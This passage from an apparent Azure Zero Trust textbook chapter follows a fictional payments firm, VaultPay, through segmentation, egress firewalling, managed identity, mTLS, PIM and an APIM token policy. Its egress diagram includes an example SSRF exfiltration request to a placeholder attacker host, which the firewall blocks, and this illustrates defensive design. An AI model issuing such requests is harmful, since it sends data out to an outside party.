- **Spoke-to-spoke traffic goes through the firewall.** Peering does not pass through, so spokes cannot talk directly unless you peer them. Do not peer them. Route spoke traffic to the hub firewall with UDRs, and allow only named flows.
- **For App Service, write NSG rules by subnet.** ASGs (groups of VMs for rules) attach to network cards (NICs). They are very good for VMs but do not apply to App Service VNet integration. Write those rules using the integration subnet's prefix.
- **Never use `AzureCloud` as a source.** It means every Azure IP in the region or the world, including attackers'. It is the service tag form of "Allow Azure services".

> **Attacker's view:** In a flat network, after my first foothold the hard part is over. I look around, find the database and the admin API, and move sideways with any credentials lying around. Now take a segmented network with identity on every call. My foothold can reach three things, and each one asks for a token I do not have. I have to start again, and I make noise.

**A worked example: a compromised merchant portal, before and after.**

| The attacker tries to reach | Flat network in month 3 | Segmented, month 4 |
|---|---|---|
| Azure SQL for payouts | Port 1433 open, SQL login available | No route from the merchant spoke. Entra-only auth anyway |
| The Ledger API | Reachable, trusted by IP | Only through the firewall to the read API, and it wants a role the portal does not have |
| The payout partner | Outbound internet open | Firewall denies: the FQDN is allowed for the payments spoke only |
| Other merchants' invoices | Same database | Still reachable through the portal's own API, so object-level checks still matter |

**Edge cases and exceptions:**

- **Peered VNets count as "VirtualNetwork".** The default `AllowVnetInBound` rule lets peered spokes in too. Your own deny rule must be above it.
- **Platform services need their own rules.** Some Azure services need specific tags for traffic in or out (APIM's management endpoint, for example). A deny-all rule for everything breaks them. Check each service's documented needs.
- **Rules by IP go out of date.** When a subnet changes size or an app moves, IP rules quietly become wrong. Review the segmentation matrix whenever the address plan changes.

> **Boundary check:** segmentation limits **where** an attacker can go, not **what** they can do once there. The last row of the table is the point. The portal's own correct path to invoices is still open. So BOLA checks inside the API are still essential.

> 🔗 **Deep dive:** how packets are routed (system routes, UDRs, effective routes) is in [How a packet really flows](#az-hub-spoke/h-how-a-packet-really-flows-system-routes-udrs-and-effective-routes).

### Azure Firewall and egress control

Most teams think about incoming traffic and forget outgoing traffic. But outgoing is where data leaves, where malware (bad software) calls its owner, and where SSRF bugs reach things they should not.

"Where does the receipt fetcher have to go?" you ask.

"To the receipts," says Amit.

"And where can it go today?"

Amit looks it up, and needs a moment. "Anywhere."

In month 5 (Chapter 7), the penetration tester will find an SSRF bug in VaultPay's receipt image fetcher. Egress control decides whether that bug can fetch `http://attacker.example/` or not.

```mermaid
sequenceDiagram
  participant PO as Payout adapter in payments spoke
  participant RF as Receipt fetcher in merchant spoke
  participant FW as Azure Firewall
  participant PT as Payout partner API
  participant X as Unknown internet host
  PO->>FW: CONNECT api.payout-partner.example 443, SNI api.payout-partner.example
  FW->>FW: application rule allows payments spoke to this FQDN
  FW->>PT: TLS forwarded
  PT-->>PO: 201 Created
  RF->>FW: GET http://x.attacker.example/collect
  FW->>FW: no rule matches, default deny, log to Sentinel
  FW-->>RF: connection reset
```

**The everyday analogy:** a company post room that sends parcels only to addresses on an approved list. A parcel to any other address comes back, and the post room notes who tried to send it.

Azure Firewall SKUs (price levels), one line each:

- **Basic:** about 250 Mbps, two fixed instances, threat intelligence only raises alerts. Fine for a very small setup.
- **Standard:** network layers L3 to L7, rules by domain name (FQDN), web categories, scales up automatically to about 30 Gbps. VaultPay's choice.
- **Premium:** adds TLS inspection, IDPS (attack detection by known patterns) and URL filtering. Worth it when you must inspect content (regulated outgoing traffic, malware hunting). It does not replace token checking.

> **Aha!** Since 31 March 2026, new VNets use **private subnets** by default, with no automatic outgoing internet access. This helps Zero Trust a lot. Outgoing traffic becomes something you design (through a firewall, NAT Gateway or a named public IP), not something you forget. Details are in [Egress: NAT Gateway, SNAT and the end of default outbound access](#az-hub-spoke/h-egress-nat-gateway-snat-and-the-end-of-default-outbound-access).

**Edge cases and exceptions:**

- **Wildcards that include strangers.** A rule for `*.blob.core.windows.net` lets a taken-over service upload to **any** storage account in Azure, including an attacker's. Allow only the exact account names you use.
- **Traffic that is not HTTP.** Application rules work on HTTP and TLS host names. For other protocols, FQDN network rules need the firewall's DNS proxy, so the firewall and the client look up names the same way.
- **Shared partner addresses.** A partner behind a CDN shares IPs with thousands of other sites, so an IP rule lets them all in. Use FQDN rules for anything behind a CDN.

> **Boundary check:** an egress allow list stops traffic to **unknown** places. It cannot stop data going to an **allowed** place. If the receipt fetcher may reach a storage account, a bug can still copy data into it. Keep each spoke's list short, with a named owner.

### Service-to-service authentication

Inside your own system, how does the Ledger API know that a call really came from the Payouts API? Not by IP. By token.

The Payouts API's managed identity gets an Entra token for the Ledger API's audience. It carries an **app role** that the Ledger API defined. The Ledger API checks it exactly as it would check a user token.

```mermaid
sequenceDiagram
  participant PA as Payouts API
  participant MI as Managed Identity endpoint
  participant E as Microsoft Entra ID
  participant LG as Ledger API
  PA->>MI: GET IDENTITY_ENDPOINT, resource api://vaultpay-ledger, header X-IDENTITY-HEADER
  MI->>E: client credentials for the managed identity, no secret leaves the platform
  E-->>MI: access token, aud api://vaultpay-ledger, roles Ledger.Reserve, idtyp app
  MI-->>PA: 200 access_token, expires_on
  PA->>LG: POST /reservations, Authorization Bearer token
  LG->>LG: check iss, aud, signature, roles contains Ledger.Reserve
  LG-->>PA: 201 Created, Location /reservations/r_552
```

Three details make this really secure, not just for show:

1. **The Ledger API defines app roles** (`Ledger.Reserve`, `Ledger.Read`) and has **assignment required** turned on. Only identities an admin has assigned can get a token with those roles. A token with no roles, from another identity in the tenant, is refused.
2. **The Ledger API checks `roles`, not only "is it a valid token".** A valid token proves who is calling. It does not prove they are allowed.
3. **The audience is exact.** A token for `api://vaultpay-payouts` must not work at the Ledger API. That stops confused deputy attacks, where a service sends on a token it received.

**The everyday analogy:** a staff ID badge that opens only the doors on your list. The badge proves who you are. The door's list decides if you may enter. A badge with no list entry is just a nice photo.

**Edge cases and exceptions:**

- **Role changes are not instant.** The platform caches managed identity tokens. A removed role can stay until the cached token expires, which can take hours. Check the current docs. To cut off access urgently, block at the network, or disable the identity's assignment and restart.
- **A system-assigned identity is created again.** Delete and redeploy an app, and its system-assigned identity gets a new object ID. So role assignments silently stop matching. Prefer user-assigned identities for anything that has assignments elsewhere.
- **Several apps share one user-assigned identity.** It is easy, but every app now has every role. Use one identity for each workload that needs different permissions.

> **Boundary check:** a valid workload token proves **which service** is calling, not that the service behaves well. A taken-over Payouts API still has `Ledger.Reserve`. Keep each role as narrow as the action, and log calls by `appid`, so you can see misuse.

> 🔗 **Deep dive:** creating the identities, assigning app roles and removing secrets are covered in [Chapter 4](#sec-managed-identity). The SwiftBite version of the same pattern is in [Step 5: services prove who they are to each other](#services-security/h-step-5-services-prove-who-they-are-to-each-other).

### mTLS: when it beats managed identity, and when it's overkill

**Mutual TLS (mTLS)** means both sides show a certificate when the TLS connection starts. The server proves its name to the client (normal TLS), and the client proves its identity to the server.

```mermaid
sequenceDiagram
  participant PO as Payout adapter
  participant BK as Payout partner gateway
  PO->>BK: ClientHello, SNI api.payout-partner.example
  BK-->>PO: ServerHello, server certificate, CertificateRequest listing accepted CAs
  PO->>PO: verify server chain and name
  PO->>BK: client certificate chain, CertificateVerify signed with the private key
  BK->>BK: chain to the CA pinned for VaultPay, EKU clientAuth, not revoked
  BK->>BK: map certificate subject to partner account VaultPay
  BK-->>PO: Finished, channel established
  PO->>BK: POST /v1/payouts, Authorization Bearer token bound to cert thumbprint
  BK-->>PO: 201 Created
```

**The everyday analogy:** at a border, two travellers show passports to each other before they talk business. Normal TLS is only the border guard showing a badge to you. mTLS is you showing yours back.

mTLS is strong. It is also a lot of work to run. You run (or rent) a CA (certificate authority), issue certificates, and renew them before they expire.

You handle revocation (cancelling certificates). You also debug failed connections with unclear errors at 02:00. So the question is not "is mTLS secure?".

It is "what does it add to what I already have?"

```mermaid
flowchart TD
  Q1{"Do both ends live in<br/>your own tenant?"}
  Q2{"Does a regulator or partner<br/>require certificate auth?"}
  Q3{"Is the client unable to<br/>get an OAuth token?"}
  Q4{"Do you need tokens that are<br/>useless if stolen?"}
  MI["Managed identity token<br/>plus normal TLS"]
  MT["mTLS at the boundary"]
  BOTH["mTLS plus a<br/>certificate-bound token"]
  DP["DPoP or mTLS-bound tokens<br/>on that flow only"]
  Q1 -->|"Yes"| Q4
  Q1 -->|"No"| Q2
  Q2 -->|"Yes"| BOTH
  Q2 -->|"No"| Q3
  Q3 -->|"Yes"| MT
  Q3 -->|"No"| BOTH
  Q4 -->|"No"| MI
  Q4 -->|"Yes"| DP
```

**mTLS is better than managed identity when:**

- **The other side is not in your Entra tenant**, and cannot use workload identity federation: a bank's payout system, a card network, an on-premises HSM. VaultPay's payout partner requires mTLS. That is not a choice; it is in the contract.
- **A standard requires it.** Open-banking style profiles (FAPI) require sender-constrained tokens (usable only by the intended sender). RFC 8705 defines how to tie an access token to a client certificate, so a stolen token is useless without the private key.
- **The client cannot do OAuth.** Some devices and old systems can hold a certificate but cannot run a token flow.
- **You receive webhooks** (calls that a partner sends to you). VaultPay's partner calls *back* with status updates. mTLS on the webhook endpoint (plus a signature on the content) proves the caller is the partner, not someone who guessed the URL.

**mTLS is too much when:**

- **Both ends are your own services in Azure.** A managed identity token over TLS already gives you strong workload identity. You get short-lived credentials (rotated by the platform), an audience per API and roles per action. Adding mTLS adds certificate work and gives very little more.
- **You are adopting a service mesh *only* to get mTLS.** A mesh is a big platform decision. If your real need is "services authenticate each other", tokens do it with less machinery. (Meshes are worth it for traffic rules and monitoring. That is a topic for the Kubernetes track.)
- **TLS ends before your code sees it.** On App Service, the platform ends TLS and passes the client certificate in the `X-ARR-ClientCert` header. That is fine. But if anyone can reach your app another way and set that header, your "mTLS" is only a header check. Make sure the only way in is the platform front end.

> **Aha!** mTLS proves which *machine* is calling. A token proves which *workload* is calling, with which *permissions*, for which *API*. For your own services, the token is the better proof. For partners outside your trust area, mTLS is often the only proof you can share.

**Edge cases and exceptions:**

- **The certificate expires on a bank holiday.** This is the most common mTLS outage. Raise alerts 30 and 7 days before expiry. Keep the next certificate trusted along with the current one, and practise rotation with the partner.
- **Revocation checks fail.** With online revocation checking, a revocation server you cannot reach can make every connection fail, or the check can be silently skipped. Decide which, and test it.
- **TLS ends before your code.** Wherever TLS ends (Application Gateway, App Service), the certificate arrives as a header. You can trust the header only if that front end is the **only** way in.

> **Mini-challenge:** the payout partner offers VaultPay a choice for webhooks: only mTLS, or only a signed payload (HMAC). Which do you choose, and why is neither enough alone?
>
> <details><summary>Answer</summary>
>
> Ask for both. If you must choose one, take the signed payload. It protects the content even through proxies, and it is easier to rotate. mTLS alone proves the caller, but not that the body arrived unchanged after TLS ended. Neither one stops a **replay** (sending a real message again), or a real message with a wrong status. That is why VaultPay adds a timestamp, removal of repeated event IDs and a fresh read from the partner's API ([Chapter 6](#sec-threat-modeling/h-mitigation-t02-verifying-the-partner-webhook)).
>
> </details>

### Just-in-time access and PIM

The last layer is people. In month 3, 14 people have the Owner role on the production subscription, all the time. Each of those accounts is a way in. Each one is only a password and a phone away from being phished.

**Privileged Identity Management (PIM)** changes "always Owner" into "Owner when asked". People are **eligible** for a role, not **active** in it. To use it, they activate it: with MFA, a reason, sometimes an approval, for a limited time. Then it ends.

```mermaid
stateDiagram-v2
  [*] --> Eligible: assigned through an access package
  Eligible --> PendingApproval: activate with MFA and justification
  PendingApproval --> Active: approver accepts
  PendingApproval --> Eligible: denied or expired
  Eligible --> Active: self-activate, low-risk roles only
  Active --> Eligible: duration ends, at most 4 hours
  Active --> Eligible: user deactivates early
  Eligible --> Removed: quarterly access review says no
  Removed --> [*]
```

PIM covers Entra roles, Azure resource roles and group membership (PIM for Groups, useful when access comes through a group). The people who use it need Entra ID P2 or Entra ID Governance licences.

Think of a safe key at a hotel desk. You sign for it, keep it only as long as you need it, and then it goes back on the hook. Use PIM together with:

- **Conditional Access authentication context**, so that activating a sensitive role requires phishing-resistant MFA from a compliant device;
- **Azure Bastion**, so nobody needs a public IP or an open RDP or SSH port to reach a VM;
- **JIT (just-in-time) VM access** in Defender for Cloud (a Defender for Servers feature; check which plan includes it). It opens a management port for one source IP for a few hours, if you cannot remove the port completely.

**A worked example: Amit's Friday fix, with PIM.** At 16:40 Amit needs to change the hub's DNS forwarding. He opens PIM and activates Network Contributor on the connectivity subscription for two hours. He writes "Private DNS forwarding for the Key Vault zone" and completes phishing-resistant MFA on his compliant laptop.

The activation is logged with his reason. At 18:40 the role ends by itself. Later, an auditor who samples the change finds a named person, a reason, a time window and the change itself.

**Edge cases and exceptions:**

- **Access through a group.** If a group is permanently Owner, PIM on the role does nothing for its members. Put the **group membership** under PIM for Groups, or make the group eligible for the role.
- **The approver is on holiday.** One single approver turns an emergency into an outage. Name at least two approvers per sensitive role.
- **Break-glass accounts.** Keep two emergency accounts that are always active, outside PIM, with an alert on every sign-in. They are the exception that keeps the rule safe.

> **Boundary check:** PIM shortens **how long** the extra rights exist, not **what** an admin can do while they are active. A phished admin who activates a role is still an admin for those two hours. Use it with phishing-resistant MFA and alerts on sensitive activations.

> 🔗 **Deep dive:** the governance side of PIM (role settings, approval chains, access reviews) is in [PIM: Owner on request, not on payroll](#az-governance-policy/h-pim-owner-on-request-not-on-payroll). How Bastion is designed is in [Bastion: nobody needs a public IP to log in](#az-hub-spoke/h-bastion-nobody-needs-a-public-ip-to-log-in).

### Protecting the data itself: three kinds of encryption

Networks and identities can fail. So Zero Trust also asks what a person gets who reaches the data anyway. **Encryption** (scrambling data so that only a key holder can read it) helps in three places. Each one stops a different thief, and none stops them all.

**An everyday example:** a locked van protects a parcel on the road, and a locked cupboard protects it in the store. Neither helps if the person with the keys opens the parcel.

The table shows what each layer stops, and what it doesn't.

| Layer | Stops | Doesn't stop |
|---|---|---|
| **In transit** (TLS) | Someone reading or changing traffic on the wire | A bad caller with a valid token |
| **At rest** (TDE for Azure SQL, storage encryption) | Someone who gets the disks, files or backups without the key | Anyone who can run a query |
| **In the application** (Always Encrypted, client-side encryption) | A database administrator or stolen query access reading the values | A break-in to the app that holds the key |

A fourth idea, **confidential computing**, protects data while it is being processed, inside hardware that the host can't look into.

This is how VaultPay can choose:

1. Name the data: card data, bank account numbers, receipts, logs.
2. Keep encryption in transit and at rest on everywhere. Azure does much of this by default, but check that clients can't fall back to plain or old protocols.
3. Ask who must **not** read a field, even with database access. Bank account numbers are a good candidate for Always Encrypted.
4. Decide who owns the keys. **Service-managed keys** are the simple default. **Customer-managed keys** in Key Vault give you control, and a new way to cause an outage.
5. Keep less. Data that you delete can't leak.

Always Encrypted has a price. The database can't search or sort those values freely, so check which queries you need first.

**Use field-level encryption** for a few highly sensitive values. Don't encrypt every column: queries become hard, and the app still sees everything.

**The mistake people make** is to answer "the database is encrypted" to "what if someone steals the data?". TDE doesn't help against SQL injection or a stolen admin sign-in. For those, you need least privilege, row checks, auditing and alerts.

### Confidential computing: what it stops and who gets keys

**Confidential computing** runs code inside protected memory, so the cloud host can't read the data while it is being used. Start by naming who you are protecting against. It answers only some of those names.

**Attestation and secure key release.** **Attestation** is signed evidence from the hardware about what is running. **Secure key release** means a key store hands out a key only when that evidence matches a written policy. For example, VaultPay and a bank could combine fraud data, with the key released only to the agreed job. The policy is the real control. If it checks only that the platform is confidential, any code on such a machine may qualify. So check measurements of the software too. Those change with every patch. Allow the current and the next approved version side by side, then remove the old one. Otherwise a routine update stops the job.

**What it does not cover.** An administrator inside the protected machine can still read data. So can a leaking program, a notebook that prints records or a user with proper query access. Public endpoints stay open. Match each threat to its own control:

| Threat | Control |
|---|---|
| Internet attacker | Private endpoints, identity checks |
| Your own admins | Just-in-time access, narrow data permissions, logging |
| Stolen disk or backup | Encryption at rest |
| Cloud host reading memory | Confidential computing |

It also narrows your choice of machines and services, so check the current support and measure speed first.

**How you see it works:** decode the attestation result and compare each claim with the policy. Then run a changed, unapproved image in a test setup. The key must be refused, and the refusal must appear in the logs.

### VaultPay after: the whole picture

```mermaid
flowchart LR
  Users["Merchants and staff"] --> AFD["Azure Front Door<br/>WAF DRS 2.2, Prevention"]
  AFD --> APIM["Azure API Management<br/>token validation, rate limits"]
  APIM --> PE1["Private Endpoint<br/>Payouts API"]
  PE1 --> App["App Service<br/>Payouts API"]
  App -->|"managed identity token"| Ledger["App Service<br/>Ledger API"]
  App --> PE2["Private Endpoint<br/>Azure SQL"]
  App --> PE3["Private Endpoint<br/>Key Vault"]
  App -->|"egress"| FW["Azure Firewall<br/>FQDN allow list"]
  FW -->|"mTLS"| Partner["Payout partner"]
  Entra["Microsoft Entra ID"] -.->|"tokens"| APIM
  Entra -.->|"tokens"| App
  Def["Defender for Cloud"] -.->|"posture and alerts"| App
```

And this is the order you did it in, because Zero Trust is built step by step, not released all at once:

```mermaid
timeline
  title VaultPay Zero Trust rollout
  Month 3 week 1 : SQL public access disabled, Entra-only auth : AzureCloud allow rule removed : Jump box deleted, Bastion added
  Month 3 week 2 : Private Endpoints for SQL, Key Vault, Storage, Service Bus : Private DNS zones linked from the hub
  Month 3 week 3 : Front Door origins locked, FDID check in APIM : WAF to Prevention on DRS 2.2
  Month 3 week 4 : APIM token validation on every API : App roles on internal APIs
  Month 4 : Spokes split, firewall egress allow list : PIM for every Owner and Contributor
  Month 5 : mTLS to payout partner and webhooks : Policy denies public endpoints by default
```

## Boundaries, trade-offs and traps

Every door costs money, and somebody must look after its lock. So not every door is worth it.

> [!CAUTION]
> Before you turn off public access, check that the service name resolves to the private address from the calling subnet.

### When to use it

"Every step? Even between two of our own services?" asks Anjali.

"Above all there," says Sanjay. "That's where nobody asked the last time."

- **Client type: anything that calls an API.** Every browser, mobile app, service and partner gets an identity and a token. There are no exceptions for "internal".
- **Trust boundary: every step that crosses one.** Internet to edge, edge to gateway, gateway to service, service to service and service to data. Also service to the outside world (egress). Each crossing gets a check.
- **Compliance reason: PCI DSS, SOC 2, ISO 27001, or any regulator who asks about segmentation.** Separate the systems that touch money or card data. This makes your audit scope smaller. A small, well-separated area is cheaper to defend than a large flat one.
- **Data stores: always.** Private Endpoints and disabled public access for SQL, Storage, Key Vault, Cosmos DB, Service Bus and AI services handling sensitive data.
- **Privileged humans: always.** PIM for every role that can change production or read sensitive data.

### When NOT to use it (or not yet)

"If checks are good, let's buy two of everything," says Rajesh.

"Then two people look after two firewalls," says Sanjay, "and each believes that the other one is watching."

- **Do not use IP allow lists as authentication.** Use them as a *filter* in addition to identity, never instead of identity. "Only from our office IP" is how Finding 2 happened.
- **Do not put mTLS everywhere "for Zero Trust".** For your own Azure services, managed identity tokens already give you workload identity. mTLS everywhere adds many certificates to manage, and outages when they expire, for little extra protection. Use mTLS at boundaries where tokens cannot reach.
- **Do not use two WAFs.** One WAF at the edge, tuned and in Prevention mode, is better than two WAFs in Detection mode tuned by two people. Add a regional Application Gateway WAF only when traffic reaches the region *without* going through Front Door.
- **Do not buy DDoS Network Protection when your only public entry point is Front Door.** Front Door already absorbs large floods for the traffic it fronts. Buy it when you have other public IPs that matter.
- **Do not run Azure Firewall Premium TLS inspection on traffic you already authenticate end to end**, unless a requirement needs content inspection. It adds delay, certificate work and a place where data is in plain text.
- **Do not move a startup with three services to a hub and four spokes on day one.** Start with Private Endpoints, token checking and PIM. Add spokes when the system and the audit scope need them.

### Hard boundaries and security traps

Many of these traps begin with the words "only for now". For example, the jump box in Finding 4 was temporary too, for eleven months.

- **"Allow Azure services and resources to access this server".** It accepts the IPs of any Azure customer. Turn it off. Use Private Endpoints and disable public network access.
- **The `AzureCloud` service tag as a source.** The same problem, at the NSG or access restriction level.
- **The `AzureFrontDoor.Backend` tag without the FDID check.** It accepts *every* Front Door profile in Azure, including one that an attacker can make cheaply in their own subscription.
- **Trust headers from clients.** `X-Internal-Caller`, `X-Forwarded-For`, `X-ARR-ClientCert`, `X-User-Id`. If a client can set it, a client can lie with it. Remove them at the gateway, and trust only values your platform sets.
- **Private Endpoint without DNS.** The name resolves to the public address, the app fails, and someone turns public access back on "just for now". Fix the DNS instead.
- **`validate-jwt` without an audience.** It accepts any valid token from your tenant, for any API, including tokens made for other apps. Always fix the audience, the issuer and, for internal APIs, the allowed client app IDs.
- **Token replay.** A bearer token works for whoever holds it until it expires. Short lifetimes, exact audiences and (for the riskiest flows) sender-constrained tokens with DPoP or mTLS binding limit the damage.
- **Broad RBAC on managed identities.** A service with Contributor on its subscription is only one SSRF away from deleting it. Give data-plane roles on the specific resource: "Key Vault Secrets User" on one vault, "Azure Service Bus Data Sender" on one queue.
- **Token bloat.** Putting every group in the token makes headers very large (some proxies reject large headers) and shows your company structure. Use app roles per API, and the groups overage method if you must use groups.
- **Rate limiting by IP behind a proxy.** Covered above: you limit Front Door, not the attacker.
- **NSGs that apply to nothing.** An NSG on a Private Endpoint subnet does nothing unless network policies are turned on for that subnet.
- **Detection mode for ever.** A WAF in Detection mode only writes logs. Set a date to switch to Prevention, tune exclusions narrowly, and switch.

```mermaid
quadrantChart
  title VaultPay Zero Trust controls by effort and risk reduction
  x-axis Low effort --> High effort
  y-axis Low risk reduction --> High risk reduction
  quadrant-1 Plan and fund
  quadrant-2 Do this week
  quadrant-3 Nice to have
  quadrant-4 Question the value
  Disable public SQL: [0.15, 0.92]
  PIM for Owner roles: [0.22, 0.86]
  APIM token validation: [0.3, 0.8]
  Lock origin to Front Door: [0.28, 0.7]
  WAF to Prevention DRS 2.2: [0.35, 0.6]
  Private Endpoints everywhere: [0.6, 0.84]
  Egress allow list: [0.68, 0.72]
  DDoS Network Protection: [0.45, 0.35]
  mTLS on internal calls: [0.85, 0.25]
  Service mesh for mTLS only: [0.93, 0.2]
```

### How to choose: one rule

"And if the money is enough for only one?" asks Rajesh. It's a fair question, and it has a clear answer.

**Put an identity check at every trust boundary and a network control behind it. If you can afford only one, choose the identity check.** Network controls limit where an attacker can go. Identity checks decide what they can do when they get there. You need both. But a perfect network with no identity is a castle, and a perfect identity layer with a flat network can still be defended.

> **Mini-challenge:** Rajesh asks for the one thing to do this week, with two days of engineering time. The options: (a) DDoS Network Protection, (b) disabling public access on the payments SQL server, (c) mTLS between the 20 internal services. Which one, and why not the others?
>
> <details><summary>Answer</summary>
>
> (b). It removes Finding 1, which has the biggest effect for the least work on the quadrant chart, and Entra-only authentication comes with it. (a) protects public IPs that VaultPay mostly does not have outside Front Door, which already absorbs large floods. (c) adds many certificates for little gain over the managed identity tokens the services already use. Some of the two days must also go to proving DNS works first. If not, (b) becomes the Friday war story.
>
> </details>

## Templates, policies and threat models

These are rules and checklists you can adapt for your own network.

### Template 1: VaultPay's Zero Trust rulebook

Copy this into your architecture standards. Each rule has a test. So a pipeline or a policy can check it, not only a reviewer's memory.

"Who makes sure that we follow all ten?" asks Rekha. "Look at the last column," you say. "For ZT-04, somebody knocks at the back door from outside. If it opens, we've failed."

| # | Rule | How it's enforced | How it's tested |
|---|---|---|---|
| ZT-01 | No data store has public network access | Azure Policy deny on `publicNetworkAccess` for SQL, Storage, Key Vault, Cosmos DB, Service Bus | Resource Graph query in the weekly compliance job |
| ZT-02 | Every API validates tokens in APIM **and** in code | APIM policy fragment required on every API, `AddMicrosoftIdentityWebApi` in the service template | Pipeline test calls each API with no token, wrong audience, expired token; expects 401 |
| ZT-03 | No IP-based trust | Access restrictions may filter, never authorise; no `AzureCloud` source in any NSG | Policy audit on NSG rules, code search for IP checks |
| ZT-04 | Origins accept only our Front Door | Private Link origin, or `AzureFrontDoor.Backend` tag plus FDID check | Direct call to origin hostname from outside must fail |
| ZT-05 | Service-to-service calls use managed identity tokens with app roles | App role assignment required on every internal API | Call with a token lacking the role; expect 403 |
| ZT-06 | Egress is allow-listed per spoke | UDR to Azure Firewall, application rules by FQDN | Firewall deny logs reviewed weekly; canary call to unknown host must fail |
| ZT-07 | WAF in Prevention on DRS 2.2 | Policy `mode` parameter in Bicep, reviewed exclusions only | Monthly WAF test suite with known-bad payload shapes |
| ZT-08 | No standing privileged access | PIM eligible only for Owner, Contributor, User Access Administrator, Key Vault Administrator | Access review quarterly, alert on any permanent active assignment |
| ZT-09 | No public management ports | Bastion only, policy deny on NSG rules allowing 22 or 3389 from the internet | Defender for Cloud recommendation count is zero |
| ZT-10 | Partner connections use mTLS plus a signed payload or bound token | Partner adapter template | Handshake test with an unknown client cert must fail |

### Template 2: segmentation matrix

Fill in one row per allowed flow. If a flow is not in this table, it is denied. For example, a new report wants data from the payments spoke. Without a row and an owner, it gets nothing, and Amit gets a phone call. That's how it should be.

| Source | Destination | Port | Path | Identity proof | Owner |
|---|---|---|---|---|---|
| Internet | Azure Front Door | 443 | Public | None at edge; token at APIM | Platform |
| Azure Front Door | Azure API Management | 443 | Front Door backend, FDID checked | Entra token (merchant or staff) | Platform |
| APIM subnet | Payouts API Private Endpoint | 443 | Edge spoke to payments spoke via firewall | Merchant token, aud payouts | Anjali |
| Payouts API integration subnet | Ledger API Private Endpoint | 443 | Same spoke | Managed identity, role `Ledger.Reserve` | Anjali |
| Payouts API integration subnet | Azure SQL Private Endpoint | 1433 | Same spoke | Managed identity, Entra-only auth | Anjali |
| Payouts API integration subnet | Key Vault Private Endpoint | 443 | Same spoke | Managed identity, Key Vault Secrets User | Vivek |
| Payout adapter | Payout partner API | 443 | Via Azure Firewall, FQDN rule | mTLS plus bound token | Anjali |
| Payout partner | Webhook receiver via Application Gateway | 443 | Public, mutual authentication at the gateway | mTLS plus HMAC signature | Anjali |
| Azure Bastion | Admin subnet VMs | 22, 3389 | Hub to spoke | PIM-activated role, Conditional Access | Sanjay |
| Merchant spoke | Payments spoke | Any | Any | **Denied** | Sanjay |

### Template 3: STRIDE at the edge, filled in

A quick STRIDE pass (a way to list threats) on only the edge and gateway. [Chapter 6](#sec-threat-modeling) shows how to do this properly for a whole feature. Rekha likes the last row best, because it isn't done yet. "A list without one open point makes me nervous," she says.

| Element | STRIDE | Threat | Control | Status |
|---|---|---|---|---|
| Front Door to origin | Spoofing | Attacker calls origin directly, skipping WAF | Private Link origin or FDID check | Done |
| APIM | Spoofing | Token for another API accepted | Audience and client app ID pinned | Done |
| APIM | Tampering | Client sets `X-Internal-Caller` | Header stripped in inbound policy | Done |
| APIM | Denial of service | Credential stuffing floods token endpoint | Front Door rate rule, External ID protections | Done |
| Payouts API | Elevation | Viewer role requests payout | Scope and role check in code | Done |
| SQL | Information disclosure | Public endpoint scanned | Public access disabled | Done |
| Egress | Information disclosure | SSRF exfiltrates to attacker host | Firewall default deny | Done |
| Admin | Elevation | Phished admin with standing Owner | PIM, phishing-resistant MFA | Month 4 |

### Template 4: Zero Trust readiness checklist for a new service

Give this list to a team on its first day, not on the evening before the release. For example, a firewall rule is written in minutes. To find its owner can take a week.

- [ ] Has its own user-assigned managed identity; no client secrets.
- [ ] Exposes app roles for every operation callers need; assignment required is on.
- [ ] Validates issuer, audience, signature, lifetime and roles in code.
- [ ] Is published through APIM with the standard token policy fragment.
- [ ] Inbound only through a Private Endpoint; public network access disabled.
- [ ] VNet-integrated with all outbound routed through the VNet.
- [ ] Every dependency it calls is listed in the segmentation matrix.
- [ ] Every external FQDN it calls is in the firewall allow list, with an owner.
- [ ] Logs requests with caller identity (the `oid` or `appid`), not tokens.
- [ ] Has a threat model from [Chapter 6](#sec-threat-modeling), reviewed in the last 12 months.

## Microsoft Entra and Azure implementation

First come the rules of the gateway, then the network, then the code of the services.

### APIM: merchant API with `validate-jwt`

This policy is on the Payouts API product. Merchant tokens come from VaultPay's External ID tenant. Named values (in double braces) hold the IDs, so the policy has no secrets written into it. Shape only: check the docs for the exact External ID issuer format for your tenant.

```xml
<policies>
  <inbound>
    <base />
    <!-- 1. Only our Front Door profile may call this gateway -->
    <check-header name="X-Azure-FDID" failed-check-httpcode="403"
                  failed-check-error-message="Forbidden" ignore-case="true">
      <value>{{frontdoor-profile-id}}</value>
    </check-header>

    <!-- 2. Strip headers a client must never be able to set -->
    <set-header name="X-Internal-Caller" exists-action="delete" />
    <set-header name="X-User-Id" exists-action="delete" />

    <!-- 3. Validate the merchant token from the External ID tenant -->
    <validate-jwt header-name="Authorization" require-scheme="Bearer"
                  failed-validation-httpcode="401"
                  failed-validation-error-message="Unauthorized"
                  require-expiration-time="true" require-signed-tokens="true"
                  clock-skew="60" output-token-variable-name="jwt">
      <openid-config url="https://{{ciam-subdomain}}.ciamlogin.com/{{ciam-tenant-id}}/v2.0/.well-known/openid-configuration" />
      <audiences>
        <audience>{{payouts-api-client-id}}</audience>
      </audiences>
      <issuers>
        <issuer>https://{{ciam-tenant-id}}.ciamlogin.com/{{ciam-tenant-id}}/v2.0</issuer>
      </issuers>
      <required-claims>
        <claim name="scp" match="any" separator=" ">
          <value>Payouts.Request</value>
        </claim>
      </required-claims>
    </validate-jwt>

    <!-- 4. Rate limit per merchant user, not per IP -->
    <rate-limit-by-key calls="10" renewal-period="60"
        counter-key="@(((Jwt)context.Variables["jwt"]).Claims.GetValueOrDefault("oid", "anonymous"))"
        increment-condition="@(context.Response.StatusCode != 429)"
        retry-after-header-name="Retry-After" />

    <!-- 5. Daily cap on the sensitive business flow -->
    <quota-by-key calls="50" renewal-period="86400"
        counter-key="@(((Jwt)context.Variables["jwt"]).Claims.GetValueOrDefault("oid", "anonymous"))" />
  </inbound>
  <backend>
    <base />
  </backend>
  <outbound>
    <base />
    <!-- Don't leak backend details -->
    <set-header name="X-Powered-By" exists-action="delete" />
    <set-header name="Server" exists-action="delete" />
  </outbound>
  <on-error>
    <base />
  </on-error>
</policies>
```

**Edge cases and exceptions:**

- **The `anonymous` bucket.** If a token reached step 4 without an `oid`, all such callers would share one counter. Here `scp` is required, so only user tokens pass, and they always have `oid`. If you ever loosen the claim check, key on `azp` for app tokens.
- **Rate limits count per gateway.** In an APIM deployment in several regions, check whether counters are shared across regions or per region. Otherwise a limit of 10 may really be 20. Check the current docs for your tier.

### APIM: internal and admin APIs with `validate-azure-ad-token`

